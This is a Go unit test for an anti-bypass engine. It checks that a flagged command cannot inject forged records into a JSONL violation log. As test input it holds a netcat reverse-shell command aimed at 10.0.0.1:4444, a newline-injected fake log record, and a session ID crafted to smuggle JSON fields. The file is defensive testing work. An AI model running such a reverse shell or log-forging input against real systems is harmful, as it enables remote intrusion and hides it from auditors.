package antibypass

import (
	"bap-edge/internal/state"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestACommandCannotForgeViolationLogRecords(t *testing.T) {
	dir := t.TempDir()
	t.Setenv("BAP_STATE_DIR", dir)
	state.ResetForTesting()
	t.Cleanup(state.ResetForTesting)

	command := "nc -e C:\\tools\\sh 10.0.0.1 4444\n{\"violation_id\":\"forged\",\"vector\":\"none\"}"
	session := `s1","vector":"harmless`
	if _, err := NewAntiBypassEngine().CheckCommand(session, command, nil); err == nil {
		t.Fatal("expected the command to be flagged")
	}

	raw, err := os.ReadFile(filepath.Join(dir, "bypass_violations.jsonl"))
	if err != nil {
		t.Fatal(err)
	}
	lines := strings.Split(strings.TrimRight(string(raw), "\n"), "\n")
	if len(lines) != 1 {
		t.Fatalf("one violation wrote %d records:\n%s", len(lines), raw)
	}
	var got AntiBypassViolation
	if err := json.Unmarshal([]byte(lines[0]), &got); err != nil {
		t.Fatalf("record is not valid JSON: %v\n%s", err, raw)
	}
	if got.Command != command || got.SessionID != session || got.Vector != "unmediated_socket_or_evasion" {
		t.Fatalf("record does not say what happened: %+v", got)
	}
}
